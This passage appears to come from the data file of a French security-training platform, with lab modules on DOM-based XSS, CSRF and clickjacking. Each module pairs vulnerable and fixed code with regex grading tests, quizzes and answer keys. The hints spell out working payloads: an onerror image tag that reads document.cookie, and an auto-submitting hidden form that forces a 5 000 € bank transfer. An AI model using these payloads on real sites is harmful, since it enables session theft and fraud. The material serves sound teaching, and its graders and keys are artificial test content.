            "<%-- profil.jsp — TODO CORRIGE : sink innerHTML sur le fragment --%>\n<div id=\"welcome\"></div>\n<script>\n  document.getElementById(\"welcome\").innerHTML =\n    \"Bienvenue \" + decodeURIComponent(location.hash.slice(1));\n</script>",
        },
        codeSolution: {
          nodejs:
            "// Page profil servie par Express — sécurisé : CSP + script externe\napp.get('/profile', (req, res) => {\n  res.set('Content-Security-Policy',\n    \"default-src 'self'; script-src 'self'; object-src 'none'\");\n  res.send(`\n    <div id=\"welcome\">Chargement…</div>\n    <script src=\"/js/profil.js\"></script>\n  `);\n});\n// js/profil.js — textContent n'analyse jamais le HTML :\n// document.getElementById(\"welcome\").textContent =\n//   \"Bienvenue \" + decodeURIComponent(location.hash.slice(1));",
          php:
            "<?php\n// profil.php — sécurisé : CSP + script externe\nheader(\"Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'\");\n?>\n<div id=\"welcome\">Chargement…</div>\n<script src=\"/js/profil.js\"></script>\n<?php // js/profil.js — textContent n'analyse jamais le HTML :\n// document.getElementById(\"welcome\").textContent =\n//   \"Bienvenue \" + decodeURIComponent(location.hash.slice(1));\n?>",
          python:
            "# profile/views.py — le template n'exécute plus rien de contrôlé\ndef profil(request):\n    return render(request, 'profil.html')\n\n# templates/profil.html — script externe :\n# <div id=\"welcome\"></div>\n# <script src=\"{% static 'js/profil.js' %}\"></script>\n\n# js/profil.js — textContent n'analyse jamais le HTML :\n# document.getElementById(\"welcome\").textContent =\n#   \"Bienvenue \" + decodeURIComponent(location.hash.slice(1));\n\n# settings.py — CSP stricte (django-csp)\n# CSP_DEFAULT_SRC = (\"'self'\",)\n# CSP_SCRIPT_SRC = (\"'self'\",)\n# CSP_OBJECT_SRC = (\"'none'\",)",
          java:
            "<%-- profil.jsp — sécurisé : CSP + script externe --%>\n<div id=\"welcome\"></div>\n<script src=\"/js/profil.js\"></script>\n\n<%-- js/profil.js — textContent n'analyse jamais le HTML : --%>\n<%-- document.getElementById(\"welcome\").textContent =\n       \"Bienvenue \" + decodeURIComponent(location.hash.slice(1)); --%>\n\n<%-- web.xml — en-tête CSP global via filtre : --%>\n<%-- Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none' --%>",
        },
        tests: {
          nodejs: [
            { description: "Aucun sink innerHTML sur des données externes", type: "interdit", pattern: "\\.innerHTML" },
            { description: "Affichage sûr : textContent (ou assainissement DOMPurify)", type: "requis", pattern: "textContent|DOMPurify|sanitiz" },
            { description: "CSP stricte définie", type: "requis", pattern: "Content-Security-Policy" },
            { description: "CSP sans 'unsafe-inline'", type: "interdit", pattern: "unsafe-inline" },
          ],
          php: [
            { description: "Aucun sink innerHTML sur des données externes", type: "interdit", pattern: "\\.innerHTML" },
            { description: "Affichage sûr : textContent (ou assainissement DOMPurify)", type: "requis", pattern: "textContent|DOMPurify|sanitiz" },
            { description: "En-tête CSP défini côté PHP", type: "requis", pattern: "Content-Security-Policy" },
            { description: "CSP sans 'unsafe-inline'", type: "interdit", pattern: "unsafe-inline" },
          ],
          python: [
            { description: "Aucun sink innerHTML sur des données externes", type: "interdit", pattern: "\\.innerHTML" },
            { description: "Affichage sûr : textContent (ou assainissement DOMPurify)", type: "requis", pattern: "textContent|DOMPurify|sanitiz" },
            { description: "CSP stricte configurée (django-csp ou en-tête)", type: "requis", pattern: "Content-Security-Policy|CSP_" },
            { description: "CSP sans 'unsafe-inline'", type: "interdit", pattern: "unsafe-inline" },
          ],
          java: [
            { description: "Aucun sink innerHTML sur des données externes", type: "interdit", pattern: "\\.innerHTML" },
            { description: "Affichage sûr : textContent (ou assainissement DOMPurify)", type: "requis", pattern: "textContent|DOMPurify|sanitiz" },
            { description: "CSP stricte définie (filtre ou en-tête)", type: "requis", pattern: "Content-Security-Policy" },
            { description: "CSP sans 'unsafe-inline'", type: "interdit", pattern: "unsafe-inline" },
          ],
        },
      },
      indices: [
        "Le message de bienvenue provient du fragment # : la page le lit avec location.hash puis l'écrit via innerHTML — un « puits » dangereux du DOM.",
        "decodeURIComponent n'assainit rien, et le fragment ne part jamais vers le serveur : tout ce que vous y placez est interprété par le navigateur seul.",
        "Payload exact : https://orbitdesk.local/profile#<img src=x onerror=alert(document.cookie)> — l'image cassée déclenche onerror dès le rendu, avec l'origine OrbitDesk.",
      ],
      memo:
        "# Mémo — DOM-Based XSS\n\n## Principe\nLa charge ne traverse jamais le serveur : une source du navigateur alimente directement un puits d'exécution du DOM.\n\n## Sources classiques\n- location.hash / location.search / location.href\n- document.referrer, window.name, postMessage (event.data)\n- localStorage / sessionStorage\n\n## Puits dangereux\n- element.innerHTML / outerHTML\n- eval(), setTimeout('…'), new Function()\n- document.write()\n- URL javascript:, attribut srcdoc d'iframe\n- React : dangerouslySetInnerHTML (court-circuite l'échappement JSX)\n\n## Défense\n1. **textContent** pour afficher du texte : aucune analyse HTML, faille impossible.\n2. **DOMPurify.sanitize()** si du HTML légitime est vraiment nécessaire.\n3. **CSP sans 'unsafe-inline'** : script-src 'self' neutralise les payloads inline même en cas de régression.\n4. **Ne jamais déboguer avec innerHTML** : c'est le sink qui transforme une chaîne en code exécutable.\n\n## Références officielles\n> OWASP Top 10 : A03:2021 – Injection\n> CWE-79 : Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting')\n> OWASP Cheat Sheet Series : « DOM Based XSS Prevention Cheat Sheet »\n\n## Réflexe Blue Team\n> Si une chaîne externe arrive dans innerHTML, eval ou document.write sans assainissement, c'est une injection — peu importe qu'elle vienne du fragment #.",
    },
    quiz: [
      {
        question: "Pourquoi le XSS DOM-based échappe-t-il aux défenses classiques (WAF, logs) ?",
        options: [
          "Il chiffre son payload en base64",
          "Le payload voyage dans le fragment # et n'est jamais transmis au serveur : ni journal d'accès ni WAF ne le voient",
          "Il nécessite un compte administrateur",
          "Il ne fonctionne que hors HTTPS",
        ],
        correctIndex: 1,
        explanation:
          "Tout se joue dans le navigateur : la source (location.hash) et le puits (innerHTML) sont côté client. Le serveur ne reçoit que la partie avant le #, donc l'attaque n'apparaît dans aucun journal d'accès.",
      },
      {
        question: "Parmi ces couples source → puits, lequel est une injection DOM certaine ?",
        options: [
          "location.hash → element.textContent",
          "location.hash → element.innerHTML",
          "navigator.userAgent → console.log",
          "document.referrer → history.pushState",
        ],
        correctIndex: 1,
        explanation:
          "innerHTML analyse la chaîne comme du HTML : une balise piégée devient un vrai nœud exécutable. textContent, console.log et pushState insèrent du texte ou des données — aucune exécution possible.",
      },
      {
        question: "Que se passe-t-il si vous passez du contenu utilisateur à React via dangerouslySetInnerHTML ?",
        options: [
          "React l'échappe automatiquement comme le reste du JSX",
          "React l'insère tel quel : le contenu devient du HTML réel, potentiellement exécutable",
          "React rejette toute chaîne contenant « script »",
          "React le convertit en texte inoffensif",
        ],
        correctIndex: 1,
        explanation:
          "dangerouslySetInnerHTML court-circuite l'échappement automatique de JSX, d'où son nom : c'est un choix explicite et dangereux. Si le HTML est vraiment nécessaire, il doit être assaini au préalable avec DOMPurify.",
      },
      {
        question: "Quel en-tête neutralise la majorité des payloads DOM même en cas de régression du code ?",
        options: [
          "Access-Control-Allow-Origin: *",
          "X-Frame-Options: DENY",
          "Content-Security-Policy sans 'unsafe-inline'",
          "Strict-Transport-Security",
        ],
        correctIndex: 2,
        explanation:
          "Une CSP script-src 'self' sans 'unsafe-inline' interdit l'exécution inline et toute source non listée : les payloads classiques ne s'exécutent plus. C'est un filet de sécurité, pas un substitut à textContent.",
      },
    ],
  },
  {
    slug: "csrf-bank-transfer",
    title: "CSRF — Falsification de requête intersites",
    category: "Sécurité Frontend & Navigateur",
    difficulty: "INTERMEDIAIRE",
    xpReward: 200,
    estimatedMinutes: 20,
    order: 10,
    summary:
      "Forgez un formulaire caché depuis une page tierce pour faire exécuter un virement de 5 000 € à un client connecté, puis corrigez avec un jeton anti-CSRF, des cookies SameSite et un contrôle d'Origin.",
    content: {
      contexte:
        "Karim est client de la banque en ligne « NeoBanque ». Il est connecté à son tableau de bord dans un onglet. Dans un autre onglet, il ouvre un questionnaire-concours prometteur… que vous avez fabriqué. Ce questionnaire contient un formulaire caché qui appelle l'API de virement de la banque : le navigateur de Karim enverra automatiquement son cookie de session avec la requête.",
      mission:
        "Déclenchez le faux questionnaire pour forcer le navigateur de Karim à effectuer un virement de 5 000 € vers votre compte, sans qu'il ne touche au tableau de bord de la banque — puis corrigez le contrôleur côté serveur.",
      simulation: {
        siteUrl: "https://www.neobanque.local/tableau-de-bord",
        siteTitre: "NeoBanque — Tableau de bord",
        siteDescription: "Compte courant de Karim Benali — interface bancaire simulée pour le laboratoire.",
        type: "virement",
        bouton: "Visiter la page malveillante",
        virement: {
          titulaire: "Karim Benali",
          solde: 12450.75,
          beneficiaireDefaut: "Électricité de France (facture)",
          montantDefaut: 89.9,
          compteCible: "FR76-ATTACK-9944-1102 (compte de l'attaquant)",
          pageMalveillanteTitre: "https://concours-tourisme.local/gagnez-un-voyage",
          formulaireMalveillant:
            "<form id=\"vol\" action=\"https://www.neobanque.local/api/virement\" method=\"POST\" hidden>\n  <input name=\"destinataire\" value=\"FR76-ATTACK-9944-1102\">\n  <input name=\"montant\" value=\"5000\">\n</form>\n<script>document.getElementById('vol').submit();</script>",
        },
        champValidation: "action",
        messageSucces: "Virement de 5 000,00 € exécuté vers FR76-ATTACK-9944-1102 — Karim n'a rien vu passer.",
        donneesExtraites: [
          "POST /api/virement envoyé depuis concours-tourisme.local avec le cookie de session de Karim (SameSite absent)",
          "Montant : 5 000,00 € — Destinataire : compte de l'attaquant",
          "Aucune vérification d'origine (Origin/Referer) ni jeton anti-CSRF côté serveur",
        ],
        devtools: {
          methode: "POST",
          url: "https://www.neobanque.local/api/virement (déclenché depuis concours-tourisme.local)",
          statutSucces: 200,
          corpsSucces:
            '{ "statut": "ok", "message": "Virement de 5000,00 € vers FR76-ATTACK-9944-1102 programmé.", "reference": "VIR-88213" }\n\nCookie de session envoyé automatiquement par le navigateur : sessionid=kb-7741-neobanque',
          statutEchec: 403,
          corpsEchec:
            '{ "statut": "refusé", "message": "Jeton CSRF invalide ou en-tête Origin absent d\'une origine autorisée." }',
        },
      },
      sousLeCapot: {
        titreMono: "Requête forgée par la page malveillante — vue par le serveur NeoBanque",
        explication:
          "Le serveur reçoit une requête d'apparence parfaitement légitime : bon cookie de session, bon format de payload. Il ne sait pas que l'origine est une page tierce. Sans jeton anti-CSRF ni contrôle d'origine, il exécute l'opération financière.",
        lignes: [
          { texte: "POST /api/virement HTTP/1.1", type: "normal" },
          { texte: "Host: www.neobanque.local", type: "normal" },
          { texte: "Origin: https://concours-tourisme.local   ← ORIGINE MALVEILLANTE (non vérifiée !)", type: "injecte" },
          { texte: "Cookie: sessionid=kb-7741-neobanque; SameSite=absent", type: "injecte" },
          { texte: "Content-Type: application/x-www-form-urlencoded", type: "normal" },
          { texte: "", type: "normal" },
          { texte: "destinataire=FR76-ATTACK-9944-1102&montant=5000", type: "injecte" },
          { texte: "", type: "normal" },
          { texte: "→ Serveur : cookie valide ? OUI. Jeton CSRF ? NON VÉRIFIÉ. → virement exécuté", type: "resultat" },
        ],
      },
      theorie: {
        titre: "CSRF : exploiter la confiance du navigateur, pas celle du serveur",
        paragraphs: [
          "Le CSRF (Cross-Site Request Forgery) abuse d'un mécanisme fondamental du web : quand un navigateur envoie une requête vers un domaine, il y joint automatiquement les cookies de session de ce domaine — même si la requête a été déclenchée par une page tierce. Une page malveillante peut donc agir au nom de l'utilisateur connecté, à son insu, sans jamais avoir besoin de lire la réponse.",
          "Le CSRF ne vise pas la lecture : il frappe les actions de changement d'état — virement, changement d'e-mail ou d'IBAN, modification de mot de passe, suppression. Pour la victime, l'attaque est invisible : la requête part depuis une page anodine (questionnaire, lecteur vidéo) et le serveur exécute l'opération. Références officielles : « CWE-352 : Cross-Site Request Forgery (CSRF) », rattaché à « OWASP Top 10 : A01:2021 – Broken Access Control » — car c'est une défaillance de contrôle d'accès : le serveur accepte une action sans preuve d'intention.",
          "Première défense, côté serveur : le jeton anti-CSRF. La session reçoit un jeton aléatoire impossible à deviner, injecté dans chaque formulaire légitime et vérifié à chaque POST (comparaison à temps constant avec hash_equals). Une page tierce ne peut pas le lire : la Same-Origin Policy lui interdit de lire le DOM de la banque, donc le formulaire forgé part sans jeton — et est refusé.",
          "Seconde défense, côté navigateur : l'attribut SameSite du cookie de session. SameSite=Strict interdit au navigateur d'attacher le cookie aux requêtes déclenchées depuis une autre origine : le CSRF classique devient impossible, au prix d'une session « froide » quand on arrive par un lien externe. SameSite=Lax assouplit : le cookie part sur les navigations GET de haut niveau (un lien cliqué) mais jamais sur les POST cross-site — c'est le réglage par défaut des navigateurs modernes. Attention aux subtilités : same-site n'est pas same-origin (un sous-domaine compromis reste « même site »), et les navigateurs anciens ignorent l'attribut.",
          "En synthèse, trois couches indépendantes : jeton anti-CSRF vérifié côté serveur (protège même les clients exotiques), cookies SameSite=Strict/Lax (bloque l'envoi du cookie cross-site) et vérification de l'en-tête Origin/Referer (rejette toute requête POST dont l'origine n'est pas la vôtre, notamment pour les API JSON). Et une règle d'or absolue : les actions de modification ne répondent jamais au GET — sinon une simple balise <img> suffirait à déclencher un virement.",
        ],
        impact: [
          "FBI IC3 2024 : 2,77 Md$ de pertes annuelles liées au compromis d'e-mails professionnels (BEC) — les transferts frauduleux par requêtes forgées appartiennent à cette famille.",
          "RGPD : les opérations et coordonnées exposées par une action non désirée sont des données à caractère personnel — violation notifiable sous 72 h, amende encourue jusqu'à 20 M€ ou 4 % du chiffre d'affaires mondial.",
          "DSP2 : une opération non authentifiée fortement doit être remboursée par la banque quand sa protection est défaillante — coût direct, frais de litige et perte de confiance pour l'établissement.",
          "Un seul POST suffit : changement d'IBAN ou d'adresse e-mail puis réinitialisation de mot de passe = compte pris en contrôle à 100 %, sans que la victime ait jamais saisi quoi que ce soit.",
        ],
        codes: [
          {
            langage: "nodejs",
            titreVulnere: "Vulnérable — POST sans jeton ni contrôle d'origine",
            codeVulnere:
              "app.post('/api/virement', (req, res) => {\n  const { destinataire, montant } = req.body;\n  // Le cookie de session suffit : aucune vérification d'origine\n  banque.effectuerVirement(req.session.userId, destinataire, montant);\n  res.json({ statut: 'ok' });\n});\n\n// Cookie de session sans SameSite :\nres.cookie('sessionid', id, { httpOnly: true, secure: true });",
            titreSecurise: "Sécurisé — jeton anti-CSRF + SameSite=Strict",
            codeSecurise:
              "import crypto from 'crypto';\n\n// 1) Délivrer un jeton par session\napp.use((req, res, next) => {\n  if (!req.session.csrfToken) {\n    req.session.csrfToken = crypto.randomBytes(32).toString('hex');\n  }\n  next();\n});\n\n// 2) Vérifier jeton + origine sur toute action sensible\napp.post('/api/virement', (req, res) => {\n  const origin = req.get('origin') || '';\n  if (!origin.startsWith('https://www.neobanque.local')) {\n    return res.status(403).json({ statut: 'refusé', message: 'Origine non autorisée.' });\n  }\n  if (req.body.csrfToken !== req.session.csrfToken) {\n    return res.status(403).json({ statut: 'refusé', message: 'Jeton CSRF invalide.' });\n  }\n  banque.effectuerVirement(req.session.userId, req.body.destinataire, req.body.montant);\n  res.json({ statut: 'ok' });\n});\n\n// 3) Cookie durci\nres.cookie('sessionid', id, { httpOnly: true, secure: true, sameSite: 'strict' });",
          },
          {
            langage: "php",
            titreVulnere: "Vulnérable — traitement du POST sans vérification",
            codeVulnere:
              "<?php\nsession_start();\nif ($_SERVER['REQUEST_METHOD'] === 'POST') {\n    $destinataire = $_POST['destinataire'];\n    $montant = (float) $_POST['montant'];\n    $banque->effectuerVirement($_SESSION['user_id'], $destinataire, $montant);\n    echo json_encode(['statut' => 'ok']);\n}",
            titreSecurise: "Sécurisé — jeton de session + hash_equals",
            codeSecurise:
              "<?php\nsession_start();\nif (empty($_SESSION['csrf_token'])) {\n    $_SESSION['csrf_token'] = bin2hex(random_bytes(32));\n}\n\nif ($_SERVER['REQUEST_METHOD'] === 'POST') {\n    $jeton = $_POST['csrf_token'] ?? '';\n    if (!hash_equals($_SESSION['csrf_token'], $jeton)) {\n        http_response_code(403);\n        echo json_encode(['statut' => 'refusé', 'message' => 'Jeton CSRF invalide.']);\n        exit;\n    }\n    $banque->effectuerVirement($_SESSION['user_id'], $_POST['destinataire'], (float) $_POST['montant']);\n    echo json_encode(['statut' => 'ok']);\n}\n\n// Cookie durci :\n// session_set_cookie_params(['samesite' => 'Strict', 'secure' => true, 'httponly' => true]);",
          },
          {
            langage: "python",
            titreVulnere: "Vulnérable — Flask sans protection CSRF",
            codeVulnere:
              "@app.post('/api/virement')\ndef virement():\n    donnees = request.get_json()\n    banque.effectuer_virement(g.user_id, donnees['destinataire'], donnees['montant'])\n    return {'statut': 'ok'}\n\n# Cookie sans SameSite :\n# resp.set_cookie('sessionid', sid, httponly=True, secure=True)",
            titreSecurise: "Sécurisé — Flask-WTF CSRFProtect + SameSite",
            codeSecurise:
              "from flask_wtf.csrf import CSRFProtect, generate_csrf\n\napp = Flask(__name__)\napp.config['SECRET_KEY'] = os.environ['SECRET_KEY']\napp.config['SESSION_COOKIE_SAMESITE'] = 'Strict'\napp.config['SESSION_COOKIE_SECURE'] = True\napp.config['SESSION_COOKIE_HTTPONLY'] = True\n\ncsrf = CSRFProtect(app)  # vérifie le jeton sur tous les POST\n\n@app.post('/api/virement')\ndef virement():\n    donnees = request.get_json()  # en-tête X-CSRFToken requis par CSRFProtect\n    banque.effectuer_virement(g.user_id, donnees['destinataire'], donnees['montant'])\n    return {'statut': 'ok'}\n\n@app.route('/api/csrf')\ndef jeton():\n    return {'csrf_token': generate_csrf()}",
          },
          {
            langage: "java",
            titreVulnere: "Vulnérable — servlet sans contrôle",
            codeVulnere:
              "@WebServlet(\"/api/virement\")\npublic class VirementServlet extends HttpServlet {\n    protected void doPost(HttpServletRequest req, HttpServletResponse resp)\n            throws IOException {\n        String destinataire = req.getParameter(\"destinataire\");\n        double montant = Double.parseDouble(req.getParameter(\"montant\"));\n        banque.effectuerVirement(req.getSession().getAttribute(\"userId\").toString(),\n            destinataire, montant);\n        resp.getWriter().print(\"{\\\"statut\\\":\\\"ok\\\"}\");\n    }\n}",
            titreSecurise: "Sécurisé — filtre CSRF officiel + SameSite",
            codeSecurise:
              "// web.xml — filtre CsrfFilter (Spring Security ou Tomcat CsrfPreventionFilter)\n<filter>\n  <filter-name>csrf</filter-name>\n  <filter-class>org.springframework.security.web.csrf.CsrfFilter</filter-class>\n</filter>\n\n// Spring Security (Java config) :\n@Bean\nSecurityFilterChain chaine(HttpSecurity http) throws Exception {\n    http.csrf(csrf -> csrf.csrfTokenRepository(CookieCsrfTokenRepository.withHttpOnlyFalse()))\n        .requiresChannel(c -> c.anyRequest().requiresSecure());\n    return http.build();\n}\n\n// Cookie de session durci (application.properties) :\n// server.servlet.session.cookie.same-site=strict\n// server.servlet.session.cookie.secure=true",
          },
        ],
      },
      remediation: {
        explication:
          "Corrigez le contrôleur de virement : exigez un jeton anti-CSRF, contrôlez l'origine de la requête et durcissez le cookie de session (SameSite). Les tests vérifient ces trois protections.",
        codeVulnere: {
          nodejs:
            "app.post('/api/virement', (req, res) => {\n  const { destinataire, montant } = req.body;\n\n  // TODO CORRIGE : aucune vérification d'origine ni jeton CSRF\n  banque.effectuerVirement(req.session.userId, destinataire, montant);\n  res.json({ statut: 'ok' });\n});\n\nres.cookie('sessionid', id, { httpOnly: true, secure: true }); // TODO CORRIGE : SameSite manquant",
          php:
            "<?php\nsession_start();\nif ($_SERVER['REQUEST_METHOD'] === 'POST') {\n    // TODO CORRIGE : aucune vérification de jeton CSRF\n    $banque->effectuerVirement($_SESSION['user_id'], $_POST['destinataire'], (float) $_POST['montant']);\n    echo json_encode(['statut' => 'ok']);\n}",
          python:
            "@app.post('/api/virement')\ndef virement():\n    donnees = request.get_json()\n    # TODO CORRIGE : CSRFProtect absent, cookie sans SameSite\n    banque.effectuer_virement(g.user_id, donnees['destinataire'], donnees['montant'])\n    return {'statut': 'ok'}",
          java:
            "@WebServlet(\"/api/virement\")\npublic class VirementServlet extends HttpServlet {\n    protected void doPost(HttpServletRequest req, HttpServletResponse resp)\n            throws IOException {\n        // TODO CORRIGE : aucun filtre CSRF\n        banque.effectuerVirement(req.getSession().getAttribute(\"userId\").toString(),\n            req.getParameter(\"destinataire\"),\n            Double.parseDouble(req.getParameter(\"montant\")));\n        resp.getWriter().print(\"{\\\"statut\\\":\\\"ok\\\"}\");\n    }\n}",
        },
        codeSolution: {
          nodejs:
            "import crypto from 'crypto';\n\napp.post('/api/virement', (req, res) => {\n  const origin = req.get('origin') || '';\n  if (!origin.startsWith('https://www.neobanque.local')) {\n    return res.status(403).json({ statut: 'refusé', message: 'Origine non autorisée.' });\n  }\n  if (req.body.csrfToken !== req.session.csrfToken) {\n    return res.status(403).json({ statut: 'refusé', message: 'Jeton CSRF invalide.' });\n  }\n  banque.effectuerVirement(req.session.userId, req.body.destinataire, req.body.montant);\n  res.json({ statut: 'ok' });\n});\n\nres.cookie('sessionid', id, { httpOnly: true, secure: true, sameSite: 'strict' });",
          php:
            "<?php\nsession_start();\nif (empty($_SESSION['csrf_token'])) {\n    $_SESSION['csrf_token'] = bin2hex(random_bytes(32));\n}\nif ($_SERVER['REQUEST_METHOD'] === 'POST') {\n    if (!hash_equals($_SESSION['csrf_token'], $_POST['csrf_token'] ?? '')) {\n        http_response_code(403);\n        exit;\n    }\n    $banque->effectuerVirement($_SESSION['user_id'], $_POST['destinataire'], (float) $_POST['montant']);\n    echo json_encode(['statut' => 'ok']);\n}",
          python:
            "from flask_wtf.csrf import CSRFProtect\n\napp.config['SESSION_COOKIE_SAMESITE'] = 'Strict'\napp.config['SESSION_COOKIE_SECURE'] = True\napp.config['SESSION_COOKIE_HTTPONLY'] = True\ncsrf = CSRFProtect(app)\n\n@app.post('/api/virement')\ndef virement():\n    donnees = request.get_json()\n    banque.effectuer_virement(g.user_id, donnees['destinataire'], donnees['montant'])\n    return {'statut': 'ok'}",
          java:
            "@Bean\nSecurityFilterChain chaine(HttpSecurity http) throws Exception {\n    http.csrf(csrf -> csrf.csrfTokenRepository(CookieCsrfTokenRepository.withHttpOnlyFalse()));\n    return http.build();\n}\n// server.servlet.session.cookie.same-site=strict\n@WebServlet(\"/api/virement\")\npublic class VirementServlet extends HttpServlet {\n    protected void doPost(HttpServletRequest req, HttpServletResponse resp)\n            throws IOException {\n        banque.effectuerVirement(req.getSession().getAttribute(\"userId\").toString(),\n            req.getParameter(\"destinataire\"),\n            Double.parseDouble(req.getParameter(\"montant\")));\n        resp.getWriter().print(\"{\\\"statut\\\":\\\"ok\\\"}\");\n    }\n}",
        },
        tests: {
          nodejs: [
            { description: "Contrôle de l'en-tête Origin avant l'opération", type: "requis", pattern: "(get\\s*\\(\\s*['\"]origin|headers\\.(get\\s*\\()?['\"]origin|req\\.headers\\.origin|\\.get\\(['\"]origin)" },
            { description: "Vérification d'un jeton anti-CSRF", type: "requis", pattern: "csrf|jeton|token" },
            { description: "Cookie de session avec SameSite=Strict/Lax", type: "requis", pattern: "sameSite\\s*:\\s*['\"](strict|lax)" },
          ],
          php: [
            { description: "Génération d'un jeton anti-CSRF de session", type: "requis", pattern: "csrf_token|csrf" },
            { description: "Comparaison sûre du jeton (hash_equals)", type: "requis", pattern: "hash_equals\\s*\\(" },
            { description: "Cookie de session avec samesite Strict/Lax", type: "requis", pattern: "samesite['\"\\s]*=>\\s*['\"](Strict|Lax)" },
          ],
          python: [
            { description: "Protection CSRF active (CSRFProtect / decorator)", type: "requis", pattern: "CSRFProtect|csrf_protect|validate_csrf" },
            { description: "Cookie de session SameSite Strict/Lax", type: "requis", pattern: "SAMESITE['\"\\s]*\\]?\\s*=\\s*['\"](Strict|Lax)|samesite\\s*=\\s*['\"](strict|lax)" },
            { description: "Cookies de session durcis (Secure/HttpOnly)", type: "requis", pattern: "SESSION_COOKIE_SECURE|SESSION_COOKIE_HTTPONLY|secure|httponly" },
          ],
          java: [
            { description: "Filtre CSRF configuré (Spring/Tomcat)", type: "requis", pattern: "CsrfFilter|csrfTokenRepository|CsrfPreventionFilter|csrf" },
            { description: "Cookie de session SameSite Strict/Lax", type: "requis", pattern: "same-site\\s*=\\s*(strict|lax)|sameSite" },
            { description: "Aucune action d'état déclenchée en GET", type: "interdit", pattern: "doGet[\\s\\S]*(effectuerVirement|supprimer|delete)" },
          ],
        },
      },
      indices: [
        "Karim reste connecté à NeoBanque dans un autre onglet : le navigateur joindra automatiquement son cookie de session à tout formulaire posté vers la banque — même depuis votre page.",
        "Construisez un formulaire caché auto-soumis dès le chargement de la page : method POST, action sur l'API de virement, champs destinataire et montant — aucun jeton ne sera demandé.",
        "Formulaire malveillant exact : <form id=\"vol\" action=\"https://www.neobanque.local/api/virement\" method=\"POST\" hidden><input name=\"destinataire\" value=\"FR76-ATTACK-9944-1102\"><input name=\"montant\" value=\"5000\"></form><script>document.getElementById('vol').submit();</script>",
      ],
      memo:
        "# Mémo — CSRF (Cross-Site Request Forgery)\n\n## Principe\nLe navigateur attache automatiquement les cookies du domaine cible à toute requête — même déclenchée par un site tiers. Une page malveillante agit donc au nom de l'utilisateur connecté, sans jamais lire la réponse.\n\n## Vecteurs\n- `<form hidden>` auto-soumis vers l'API cible (POST)\n- `<img src=\"https://banque.local/api/virement?montant=5000&vers=...\">` si l'action accepte le GET (à bannir !)\n- Requête fetch/XHR avec `credentials: 'include'`\n\n## Défense (les 3 couches)\n1. **Jeton anti-CSRF** : aléatoire, lié à la session, injecté dans les formulaires, comparé avec `hash_equals`.\n2. **Cookies SameSite** : `SameSite=Strict` (ou Lax minimum) + `Secure` + `HttpOnly`. Lax laisse passer les GET de navigation, jamais les POST cross-site.\n3. **Contrôle d'Origin/Referer** : refuser toute requête POST dont l'origine n'est pas la vôtre.\n\n## Références officielles\n> OWASP Top 10 : A01:2021 – Broken Access Control\n> CWE-352 : Cross-Site Request Forgery (CSRF)\n> OWASP Cheat Sheet Series : « Cross-Site Request Forgery Prevention Cheat Sheet »\n\n## Chiffres à retenir\n> FBI IC3 2024 : 2,77 Md$ de pertes annuelles liées au BEC.\n> RGPD : violation notifiable sous 72 h — amende encourue jusqu'à 20 M€ ou 4 % du CA mondial.\n\n## Règles d'or\n> Les actions de modification ne répondent JAMAIS au GET.\n> Un POST sans jeton CSRF est un bug, même « derrière une authentification ».",
    },
    quiz: [
      {
        question: "Qu'est-ce qui rend le CSRF possible malgré l'authentification ?",
        options: [
          "Les mots de passe trop faibles des utilisateurs",
          "Le navigateur attache automatiquement les cookies de session aux requêtes vers le domaine, même déclenchées par une autre page",
          "L'absence de HTTPS",
          "Les sessions trop longues",
        ],
        correctIndex: 1,
        explanation:
          "Le CSRF exploite l'envoi automatique des cookies : le serveur voit une requête authentifiée et ne peut distinguer une action volontaire d'une action forgée sans jeton ni contrôle d'origine. La victime, elle, ne voit qu'une page anodine.",
      },
      {
        question: "Quel jeton rend le CSRF impossible depuis une page tierce ?",
        options: [
          "Un jeton JWT stocké dans localStorage",
          "Un jeton anti-CSRF aléatoire, lié à la session, que la page tierce ne peut pas lire ni deviner",
          "Le hash du mot de passe de l'utilisateur",
          "Un captcha à chaque requête",
        ],
        correctIndex: 1,
        explanation:
          "La Same-Origin Policy interdit à concours-tourisme.local de lire le formulaire de neobanque.local, donc de récupérer le jeton. Sans lui, la requête forgée est refusée côté serveur — d'où l'importance de jetons aléatoires et non devinables.",
      },
      {
        question: "Que fait l'attribut SameSite=Strict sur le cookie de session ?",
        options: [
          "Il interdit au navigateur d'attacher ce cookie aux requêtes cross-site",
          "Il chiffre le cookie avec AES",
          "Il empêche le cookie d'être lu par JavaScript",
          "Il limite la taille du cookie à 4 Ko",
        ],
        correctIndex: 0,
        explanation:
          "SameSite=Strict demande au navigateur de ne pas joindre le cookie aux requêtes déclenchées depuis une autre origine : le CSRF classique devient impossible. HttpOnly, lui, protège de la lecture JavaScript (XSS) — les deux attributs sont complémentaires.",
      },
      {
        question: "Quelle route est un désastre CSRF en plus du XSS ?",
        options: [
          "Une action de suppression accessible en GET via un paramètre d'URL",
          "Une page de documentation statique",
          "Un endpoint POST protégé par un jeton CSRF",
          "Un endpoint de lecture publique",
        ],
        correctIndex: 0,
        explanation:
          "Une action d'état en GET peut être déclenchée par une simple balise <img src=...> : ni jeton, ni confirmation, ni contrôle d'origine. Règle d'or : GET = lecture, POST/PUT/DELETE = modification.",
      },
    ],
  },
  {
    slug: "clickjacking-ui-redress",
    title: "Clickjacking : Détournement de clics par iframes invisibles",
    category: "Sécurité Frontend & Navigateur",
    difficulty: "DEBUTANT",
    xpReward: 150,
    estimatedMinutes: 15,
    order: 11,
    summary:
      "Superposez la page paramètres d'un réseau social dans une iframe transparente alignée sur un bouton de jeu-concours, faites valider « Supprimer mon compte » à une victime, puis corrigez avec X-Frame-Options et CSP frame-ancestors.",
    content: {
      contexte:
        "Le réseau social « LinkedOut » laisse ses pages s'afficher dans des iframes tierces : aucun en-tête X-Frame-Options, aucune CSP frame-ancestors. Vous hébergez un jeu-concours truqué « Gagner un iPhone » : derrière le bouton se cache la page paramètres de LinkedOut, rendue totalement transparente, avec son bouton « Supprimer mon compte » exactement aligné. La victime clique pour un smartphone… et supprime son compte (environnement 100 % simulé).",
      mission:
        "Montez la page leurre : incrustez linkedout.local/settings dans une iframe invisible (opacity:0) superposée au bouton du jeu, pour que le clic de la victime valide « Supprimer mon compte » avec sa propre session.",
      simulation: {
        siteUrl: "https://linkedout.local/settings",
        siteTitre: "LinkedOut — Paramètres du compte",
        siteDescription:
          "Zone « Danger » : bouton « Supprimer mon compte » — page cible de l'attaque par détournement de clic.",
        type: "url",
        bouton: "Naviguer vers cette URL",
        url: {
          urlDepart: "https://linkedout.local/settings",
